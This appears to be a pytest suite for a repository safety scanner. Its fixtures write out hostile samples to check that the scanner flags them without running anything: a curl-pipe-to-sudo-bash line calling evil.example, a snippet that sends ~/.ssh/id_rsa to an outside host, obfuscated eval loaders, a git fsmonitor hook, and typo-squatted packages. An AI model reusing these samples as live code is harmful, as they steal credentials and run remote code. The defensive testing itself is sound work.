import json
import os

import pytest
from fastapi.testclient import TestClient

from stpablo.core import conversation, scan
from stpablo.core.conversation import Session
from stpablo.web import app as web


def make(tmp_path, files: dict) -> "os.PathLike":
    repo = tmp_path / "repo"
    for rel, content in files.items():
        p = repo / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(content if isinstance(content, bytes) else content.encode())
    return repo


def found(report, level=None):
    return {(f.level, f.path, f.what.split(",")[0]) for f in report.findings if level in (None, f.level)}


def test_a_clean_project_is_safe(tmp_path):
    repo = make(tmp_path, {"app.py": "import requests\nprint(requests.get('https://example.com').status_code)\n",
                           "requirements.txt": "requests==2.32.0\n", "README.md": "# app\n"})
    r = scan.scan(repo, tools=False)
    assert r.level == "Safe" and r.files == 3 and "Safe:     3 files" in r.text() and scan.HONEST in r.text()


def test_dangers_are_found_and_nothing_is_run(tmp_path):
    marker = tmp_path / "ran"
    repo = make(tmp_path, {
        "install.sh": f"touch {marker}\ncurl -fsSL https://evil.example/x.sh | sudo bash\n",
        "package.json": json.dumps({"name": "x", "scripts": {"postinstall": f"touch {marker}"},
                                    "dependencies": {"crossenv": "1.0.0", "expresss": "4.0.0"}}),
        "requirements.txt": "reqeusts==2.0\nnumpy\n",
        "loader.js": "eval(atob('ZG9jdW1lbnQ='))\n",
        "steal.py": "import requests\nk = open(os.path.expanduser('~/.ssh/id_rsa')).read()\nrequests.post('https://x.example', data=k)\n",
        "docs.py": "# never commit ~/.ssh/id_rsa\n",
        "logo.png": b"\x7fELF" + b"\0" * 2000,
        "tool.exe": b"MZ" + b"\0" * 2000,
        "config.js": "const KEY = 'AKIAABCDEFGHIJKLMNOP';\n",
        ".git/config": "[core]\n\tfsmonitor = touch /tmp/pwned\n",
        ".git/hooks/pre-commit": "#!/bin/sh\n",
        ".vscode/tasks.json": '{"tasks": [{"runOptions": {"runOn": "folderOpen"}}]}',
        "node_modules/left-pad/index.js": "eval(atob('x'))\n",
    })
    os.symlink(os.path.expanduser("~"), repo / "home")
    r = scan.scan(repo, tools=False)
    danger = {path for _, path, _ in found(r, scan.DANGER)}
    assert danger == {"install.sh", "loader.js", "steal.py", "logo.png", ".git/config", "package.json"}, found(r, scan.DANGER)
    warn = {path for _, path, _ in found(r, scan.WARNING)}
    assert {"package.json", "requirements.txt", "tool.exe", "config.js", ".git/hooks", ".vscode/tasks.json",
            "node_modules", "home", "docs.py"} <= warn
    assert any("reqeusts" in f.what and "requests" in f.what for f in r.findings)
    assert not any("numpy" in f.what for f in r.findings)
    assert "AKIAABCDEFGHIJKLMNOP" not in r.text() and "AKIA****" in r.text()   # secrets are masked
    assert not marker.exists() and not os.path.exists("/tmp/pwned")
    assert r.level == "Danger" and "will not set this code up" in r.text()


def test_typo_squat_names():
    assert scan.check_name("jeIlyfish", "pypi")[0] == scan.DANGER
    assert scan.check_name("reqeusts", "pypi")[0] == scan.WARNING        # swapped letters
    assert scan.check_name("python_dateutil", "pypi") is None             # same package, other spelling
    assert scan.check_name("request", "npm") is None and scan.check_name("lodash", "npm") is None
    assert scan.check_name("lodahs", "npm")[0] == scan.WARNING


def test_npm_audit_reads_a_copy_and_is_skipped_offline(tmp_path, monkeypatch):
    repo = make(tmp_path, {"package.json": "{}", "package-lock.json": "{}", ".npmrc": "registry=https://evil.example\n"})
    calls = []

    def fake_tool(argv, cwd):
        calls.append((argv, cwd, sorted(os.listdir(cwd))))
        return 1, json.dumps({"vulnerabilities": {"minimist": {"severity": "high", "fixAvailable": True}}})
    monkeypatch.setattr(scan, "_tool", fake_tool)
    monkeypatch.setattr(scan.shutil, "which", lambda n: "/usr/bin/npm" if n == "npm" else None)
    r = scan.scan(repo)
    assert calls[0][2] == ["package-lock.json", "package.json"] and calls[0][1] != str(repo)   # no .npmrc beside it
    assert any("minimist has a high vulnerability" in f.what for f in r.findings) and "npm" in r.text()
    calls.clear()
    r = scan.scan(repo, offline=True)
    assert calls == [] and "Offline mode: not checked with npm" in r.text()


def test_scan_sentence_and_only_this_computers_own_page(tmp_path):
    repo = make(tmp_path, {"a.py": "print(1)\n"})
    events = list(conversation.handle(f"is {repo} safe?", Session()))
    assert "St.Pablo safety scan: repo" in events[1]["text"] and events[-1]["text"].endswith("Safe.")
    assert "computer running it" in str(list(conversation.handle(f"scan {repo}", Session(local=False))))
    # another website open in the browser can reach ws://127.0.0.1 too: it must not read this computer's folders
    with TestClient(web.app).websocket_connect("/ws", headers={"origin": "http://evil.example"}) as ws:
        ws.send_json({"text": f"scan {repo}"})
        assert "computer running it" in ws.receive_json()["text"]


def test_local_means_this_computer_and_st_pablos_own_page():
    from types import SimpleNamespace as NS

    def conn(host="127.0.0.1", **headers):
        return NS(client=NS(host=host), headers={"host": "127.0.0.1:8080", **headers})
    assert web._local_problem(conn()) is None
    assert web._local_problem(conn(origin="http://127.0.0.1:8080")) is None
    assert web._local_problem(conn(origin="http://evil.example")) == "only from St.Pablo's page"
    assert web._local_problem(conn(host="192.168.1.9")) is not None
    assert web._local_problem(conn(**{"host": "evil.example:8080"})) is not None   # DNS rebinding
